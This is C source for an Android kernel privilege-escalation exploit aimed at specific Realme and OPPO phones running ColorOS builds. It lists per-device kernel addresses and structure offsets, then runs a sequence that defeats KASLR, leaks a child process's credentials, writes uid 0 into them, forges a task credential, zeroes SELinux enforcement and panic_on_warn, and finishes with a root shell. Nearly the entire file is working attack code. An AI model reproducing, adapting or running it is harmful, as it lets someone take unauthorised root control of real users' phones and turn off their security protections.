    0xab7fcULL,             /* copy_process_low21                      */
    0xffffffc08213f1e0ULL,  /* root_user_static                        */
    0xffffffc08213ef50ULL,  /* init_user_ns_static                     */
    0xffffffc082140cb0ULL,  /* init_ucounts_static                     */
    0xffffffc082140740ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0xab93cULL,             /* task_alloc_site_low21: copy_process+0x140 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_6,
    "RMX5085",              /* device_match: GT 7T model prefix        */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme 16 Pro (RMX5120) ColorOS 17 build 17.0.1.200 (EX01) -
 *   Linux 6.1.172-android14-11-o-gf87ad508a2ff.
 * Device-pinned copy of p3ultra-1702. Pre-fix at +0x69c.
 */
static const struct target_profile profile_rmx5120_cos17 = {
    "rmx5120-cos17",
    "6.1.172-android14-11-o-gf87ad508a2ff",
    4096UL, 12, 1, 8192UL,
    0xffffffc0085b0548ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x1b0548ULL,            /* timer_site_low21                        */
    0xffffffc00a28f350ULL,  /* selinux_state_static                    */
    0xffffffc00a03b0ccULL,  /* panic_on_warn_static                    */
    0x1c38a4ULL,            /* copy_process_low21                      */
    0xffffffc00a060b80ULL,  /* root_user_static                        */
    0xffffffc00a0608f0ULL,  /* init_user_ns_static                     */
    0xffffffc00a062408ULL,  /* init_ucounts_static                     */
    0xffffffc00a061ea0ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened for VA39 direct map) */
    0x1c3a04ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    "RMX5120",              /* device_match: Realme 16 Pro model prefix */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme C100x (RMX5266) ColorOS 17 build 17.0.1.210 (EX01) -
 *   Linux 6.18.21-android17-5-o-g0c713bb30395-4k.
 * 6.18 layout: task_struct 0x1280, cred 0xb8, k_itimer 0x180,
 * task->cred 0x908, SELinux cred offset 0x10. Pre-fix at +0x440.
 * Slab order 1 assumes 15 or fewer CPUs; 16+ CPUs need order 2.
 */
static const struct target_profile profile_rmx5266_cos17 = {
    "rmx5266-cos17",
    "6.18.21-android17-5-o-g0c713bb30395-4k",
    4096UL, 12, 1, 8192UL,
    0xffffffc080211208ULL,  /* static_timer_site: do_timer_create+0xe8 */
    0x11208ULL,             /* timer_site_low21                        */
    0xffffffc0829d8658ULL,  /* selinux_state_static                    */
    0xffffffc08272bf10ULL,  /* panic_on_warn_static                    */
    0xf3f34ULL,             /* copy_process_low21                      */
    0xffffffc082751488ULL,  /* root_user_static                        */
    0xffffffc0827511d8ULL,  /* init_user_ns_static                     */
    0xffffffc082753008ULL,  /* init_ucounts_static                     */
    0xffffffc082752b48ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened for VA39 direct map) */
    0xf4c10ULL,             /* task_alloc_site_low21: dup_task_struct+0x54 */
    0x1280ULL,              /* task_alloc_bytes (fallback only)        */
    "android17-6.18",       /* kmi                                     */
    0x180ULL,               /* timer_alloc                             */
    0xb8ULL,                /* cred_req                                */
    0xc0ULL,                /* cred_alloc                              */
    8U,                     /* cred_uid_off                            */
    0x908ULL,               /* off_task_cred                           */
    16U,                    /* selinux_cred_off                        */
    0x1780ULL,              /* task_alloc_max                          */
    NULL,                   /* device_match: unique kernel build       */
    0xe0U,                  /* k_itimer_it_off                         */
    24U,                    /* trace_req_off                           */
    32U,                    /* trace_alloc_off                         */
};

/*
 * Realme 16 (RMX5171) ColorOS 17 build 17.0.0.120 (EX01) -
 *   Linux 6.18.21-android17-5-o-g7ce1be52d785-4k.
 * Same 6.18 layout as rmx5266-cos17; timer site differs. Pre-fix at +0x440.
 * Slab order 1 assumes 15 or fewer CPUs.
 */
static const struct target_profile profile_rmx5171_cos17 = {
    "rmx5171-cos17",
    "6.18.21-android17-5-o-g7ce1be52d785-4k",
    4096UL, 12, 1, 8192UL,
    0xffffffc080211170ULL,  /* static_timer_site: do_timer_create+0xe8 */
    0x11170ULL,             /* timer_site_low21                        */
    0xffffffc0829d8658ULL,  /* selinux_state_static                    */
    0xffffffc08272bf10ULL,  /* panic_on_warn_static                    */
    0xf3f34ULL,             /* copy_process_low21                      */
    0xffffffc082751488ULL,  /* root_user_static                        */
    0xffffffc0827511d8ULL,  /* init_user_ns_static                     */
    0xffffffc082753008ULL,  /* init_ucounts_static                     */
    0xffffffc082752b48ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened for VA39 direct map) */
    0xf4c10ULL,             /* task_alloc_site_low21: dup_task_struct+0x54 */
    0x1280ULL,              /* task_alloc_bytes (fallback only)        */
    "android17-6.18",       /* kmi                                     */
    0x180ULL,               /* timer_alloc                             */
    0xb8ULL,                /* cred_req                                */
    0xc0ULL,                /* cred_alloc                              */
    8U,                     /* cred_uid_off                            */
    0x908ULL,               /* off_task_cred                           */
    16U,                    /* selinux_cred_off                        */
    0x1780ULL,              /* task_alloc_max                          */
    NULL,                   /* device_match: unique kernel build       */
    0xe0U,                  /* k_itimer_it_off                         */
    24U,                    /* trace_req_off                           */
    32U,                    /* trace_alloc_off                         */
};

/*
 * OPPO K14 Plus 5G (CPH3009) ColorOS 17 build 17.0.1.201 (EX01C30P01) -
 *   Linux 6.1.172-android14-11-g91529065029f-ab16631367.
 * Task allocation is in dup_task_struct. Pre-fix at +0x3e8.
 */
static const struct target_profile profile_k14plus_cos17 = {
    "k14plus-cos17",
    "6.1.172-android14-11-g91529065029f-ab16631367",
    4096UL, 12, 1, 8192UL,
    0xffffffc008193290ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x193290ULL,            /* timer_site_low21                        */
    0xffffffc00a27d848ULL,  /* selinux_state_static                    */
    0xffffffc00a02ac0cULL,  /* panic_on_warn_static                    */
    0xa9a98ULL,             /* copy_process_low21                      */
    0xffffffc00a0505c0ULL,  /* root_user_static                        */
    0xffffffc00a050330ULL,  /* init_user_ns_static                     */
    0xffffffc00a051e48ULL,  /* init_ucounts_static                     */
    0xffffffc00a0518e0ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0xaba24ULL,             /* task_alloc_site_low21: dup_task_struct+0x54 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    "CPH3009",              /* device_match: K14 Plus model prefix     */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

static const struct target_profile *const g_profiles[] = {
    &profile_p3pro_1300,
    &profile_gt6t_1200,
    &profile_gt6t_1310,
    &profile_gt6t_1320,
    &profile_gt6_1310,
    &profile_gt6_1701,
    &profile_p3_1310,
    &profile_p3pro_1310,
    &profile_p3ultra_1310,
    &profile_p4_1300,
    &profile_p4_1700,
    &profile_gt7_a16,
    &profile_reno13_cos16,
    &profile_reno13_1701,
    &profile_p3ultra_1702,
    &profile_p3_1701,
    &profile_gt7_1702,
    &profile_reno14_cos17,
    &profile_k13_1701,
    &profile_k13t_1701,
    &profile_gt7pro_1701,
    &profile_gt7t_1701,
    &profile_rmx5120_cos17,
    &profile_rmx5266_cos17,
    &profile_rmx5171_cos17,
    &profile_k14plus_cos17,
};

#define NPROFILES (sizeof(g_profiles) / sizeof(g_profiles[0]))

static int g_allow_unknown;

static void detect_target(void)
{
    struct utsname u;
    char dev[PROP_VALUE_MAX];
    long ps;
    size_t i;

    if (uname(&u) == 0)
        snprintf(g_kernel, sizeof(g_kernel), "%s", u.release);

    dev[0] = '\0';
    if (__system_property_get("ro.product.device", dev) > 0 && dev[0])
        snprintf(g_device, sizeof(g_device), "%s", dev);

    /* OPPO reports the CPH model in ro.product.model, not .device.
     * Keep both so device_match pins work on either convention. */
    {
        char model[PROP_VALUE_MAX];

        model[0] = '\0';
        if (__system_property_get("ro.product.model", model) > 0 && model[0])
        {
            size_t dl = strlen(g_device), ml = strlen(model);

            if (dl && ml && strncmp(g_device, model, dl < ml ? dl : ml) != 0)
            {
                /* different strings: append for the device log line */
                if (dl + 1 + ml < sizeof(g_device))
                {
                    g_device[dl] = '/';
                    strcpy(g_device + dl + 1, model);
                }
            }
            else if (!dl)
            {
                snprintf(g_device, sizeof(g_device), "%s", model);
            }
        }
    }

    /*
     * Two passes: a profile pinned to this device wins over a generic one
     * with the same kernel string (several phones share one GKI Image).
     * The pin matches as a prefix of ro.product.device (RE6xxx style)
     * or of ro.product.model (CPHxxxx style on OPPO), either of which
     * may be present in g_device ("device/model").
     */
    for (i = 0; i < NPROFILES; i++)
    {
        const char *pin = g_profiles[i]->device_match;
        const char *slash;
        int hit = 0;

        if (!pin || !g_device[0] ||
            !strstr(g_kernel, g_profiles[i]->kernel_match))
            continue;
        if (!strncmp(pin, g_device, strlen(pin)))
            hit = 1;
        slash = strchr(g_device, '/');
        if (!hit && slash && !strncmp(pin, slash + 1, strlen(pin)))
            hit = 1;
        if (hit)
        {
            g_tgt = g_profiles[i];
            break;
        }
    }
    if (i == NPROFILES)
    {
        for (i = 0; i < NPROFILES; i++)
        {
            if (g_profiles[i]->device_match)
                continue;
            if (strstr(g_kernel, g_profiles[i]->kernel_match))
            {
                g_tgt = g_profiles[i];
                break;
            }
        }
    }

    logf("[+] device=%s kernel=%s\n", g_device, g_kernel);

    if (i == NPROFILES && g_allow_unknown)
    {
        logf("[survey] unknown kernel \"%s\": continuing with default "
             "profile %s for measurement only (no writes)\n",
             g_kernel, g_tgt->name);
        return;
    }

    if (i == NPROFILES)
    {
        logf("[-] unsupported kernel \"%s\"\n", g_kernel);
        logf("[-] this build knows these profiles:\n");
        for (i = 0; i < NPROFILES; i++)
        {
            if (g_profiles[i]->device_match)
                logf("      %-12s %s (device %s)\n",
                     g_profiles[i]->name, g_profiles[i]->kernel_match,
                     g_profiles[i]->device_match);
            else
                logf("      %-12s %s\n",
                     g_profiles[i]->name, g_profiles[i]->kernel_match);
        }
        _exit(1);
    }

    ps = sysconf(_SC_PAGESIZE);
    if (ps != (long)PAGE)
    {
        logf("[-] page size mismatch: got %ld, profile %s expects %lu\n",
             ps, g_tgt->name, PAGE);
        _exit(1);
    }

    logf("[+] pagesize=%ld profile=%s timer_site=%#llx copy_process=%#llx\n",
         ps, g_tgt->name,
         (unsigned long long)STATIC_TIMER_SITE,
         (unsigned long long)COPY_PROCESS_LOW21);
}

struct survey_cand {
    unsigned long long low21, req, alloc, site;
    int cnt;
};

static int survey_cmp(const void *a, const void *b)
{
    const struct survey_cand *x = a, *y = b;

    return (y->cnt > x->cnt) - (y->cnt < x->cnt);
}

/*
 * Empirical allocation survey (porting aid for unknown kernel builds):
 * groups kmem_cache_alloc trace records by (call-site low21, req, alloc)
 * so the real timer-alloc and task-alloc sites/sizes can be read off
 * the live kernel without a kernel image. Timer records dominate
 * phase 1 (4096 timer_create calls); task records dominate phase 2
 * (64 forks). Read-only: creates and deletes its own timers/children.
 */
static void survey_group(const unsigned char *raw, size_t n, int pid,
                         const char *label)
{
    static struct survey_cand cands[128];
    int nc = 0;

    for (size_t i = 8; i + TRACE_ALLOC_OFF + 8 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc, low21;
        int found = -1, k;

        if ((int)u32(raw, i - 4) != pid)
            continue;
        site = u64(raw, i);
        ptr = u64(raw, i + 8);
        req = u64(raw, i + TRACE_REQ_OFF);
        alloc = u64(raw, i + TRACE_ALLOC_OFF);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        if (req != alloc || req < 0x40 || req > 0x2000)
            continue;
        low21 = site & 0x1fffffULL;
        for (k = 0; k < nc; k++)
            if (cands[k].low21 == low21 && cands[k].req == req &&
                cands[k].alloc == alloc)
            {
                found = k;
                break;
            }
        if (found < 0)
        {
            if (nc >= 128)
                continue;
            found = nc++;
            cands[found].low21 = low21;
            cands[found].req = req;
            cands[found].alloc = alloc;
            cands[found].site = site;
            cands[found].cnt = 0;
        }
        cands[found].cnt++;
    }
    qsort(cands, nc, sizeof(cands[0]), survey_cmp);
    logf("[survey] %s candidates=%d (pid=%d)\n", label, nc, pid);
    for (int k = 0; k < nc && k < 12; k++)
        logf("[survey] #%d cnt=%d site=%#llx low21=%#llx req=%#llx "
             "alloc=%#llx\n",
             k, cands[k].cnt, cands[k].site, cands[k].low21, cands[k].req,
             cands[k].alloc);
}

static void run_survey(unsigned char *raw)
{
    int me = getpid();
    timer_t *ts = calloc(4096, sizeof(timer_t));
    struct sigevent ev;
    int made = 0;
    long n;

    if (!ts)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    trace_start();
    for (int i = 0; i < 4096; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &ts[i]) == 0)
            made++;
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    logf("[survey] timers made=%d bytes=%ld\n", made, n);
    if (n > 0)
        survey_group(raw, (size_t)n, me, "timer?");
    for (int i = 0; i < made; i++)
        timer_delete(ts[i]);
    free(ts);

    trace_start();
    for (int i = 0; i < 64; i++)
    {
        pid_t c = fork();

        if (c == 0)
            _exit(42);
        if (c > 0)
            waitpid(c, NULL, 0);
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    logf("[survey] forks done bytes=%ld\n", n);
    if (n > 0)
        survey_group(raw, (size_t)n, me, "task?");
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    log_open();
    logf("=== start pid=%d argc=%d argv0=\"%s\" argv1=\"%s\" ===\n",
         getpid(), argc,
         argc > 0 && argv[0] ? argv[0] : "(null)",
         argc > 1 && argv[1] ? argv[1] : "(none)");
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    /* Read-only measuring modes must work on kernels with no profile
     * yet: survey groups raw allocations, probe/leak only observe. */
    if (argc > 1 && (!strcmp(argv[1], "survey") || !strcmp(argv[1], "probe") ||
                     !strcmp(argv[1], "leak") || !strcmp(argv[1], "ids")))
        g_allow_unknown = 1;

    detect_target();
    if (argc > 1 && !strcmp(argv[1], "target"))
    {
        printf("target=%s\ndevice=%s\nkernel=%s\npagesize=%lu\n"
               "profile=%s\ntimer_site=%#llx\n",
               g_tgt->name, g_device, g_kernel, (unsigned long)PAGE,
               g_tgt->name, (unsigned long long)STATIC_TIMER_SITE);
        return 0;
    }

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "probe"))
        g_probe = 1;
    if (argc > 1 && !strcmp(argv[1], "survey"))
        g_survey = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
    {
        struct timespec ts = {.tv_sec = 10, .tv_nsec = 0};

        while (nanosleep(&ts, &ts) && errno == EINTR)
            ;
        _exit(42);
    }

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d mode shell=%d fake=%d probe=%d leak=%d ids=%d\n",
         getpid(), g_cpu, shell_mode, g_fake_stage, g_probe, leak_only,
         ids_only);
    if (wr(TR "/buffer_size_kb", "8192\n"))
        logf("[!] buffer_size_kb write failed\n");
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;
    if (g_survey)
    {
        run_survey(raw);
        return 0;
    }
    if (g_probe)
    {
        run_probe(raw);
        return 0;
    }

    {
        unsigned long long known_base = parse_ull_env("FPS_KNOWN_BASE");
        unsigned long long known_slide = parse_ull_env("FPS_KNOWN_SLIDE");

        if (known_slide && slide_sane(known_slide))
            g_slide = known_slide;
        else if (known_slide)
            logf("[!] ignoring insane FPS_KNOWN_SLIDE=%#llx\n", known_slide);
        if (known_base && !(known_base & (PAGE - 1)) &&
            known_base >= LINEAR_MIN && known_base <= LINEAR_MAX)
        {
            g_base = known_base;
            g_known_base = 1;
            logf("[+] using persisted per-boot base=%#llx slide=%#llx "
                 "(skipping calibration)\n",
                 g_base, g_slide);
        }
        else
        {
            if (known_base)
                logf("[!] ignoring invalid FPS_KNOWN_BASE=%#llx\n", known_base);
            g_base = calibrate_base(raw);
        }
    }
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage)
        write_ksu_script();
    ensure_pool();
    ensure_raw();

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc))
            park_forever("fake cred write failed");
        if (!g_slide)
            park_forever("no KASLR slide");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        /* Zero only selinux_state.enforcing. Target selinux_state - 7 so the
         * 8-byte write ends at enforcing and leaves checkreqprot/initialized
         * intact. The preceding 4-byte qspinlock is zero while unlocked.
         * Targeting selinux_state itself clears initialized and breaks setcontext. */
        if (stage_write(SELINUX_STATE_STATIC + g_slide - 7, 0,
                        "selinux", raw, NULL))
            park_forever("selinux write failed");
        if (read_panic_on_warn() != 0 &&
            stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                        "panic_on_warn", raw, NULL))
            park_forever("panic_on_warn write failed");
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (g_fake_stage)
        {
            if (waitpid(C, &st, WNOHANG) == C)
                logf("[+] child exit status=%#x\n", st);
            else
                logf("[+] child %d parked holding fake cred\n", C);
        }
        else if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}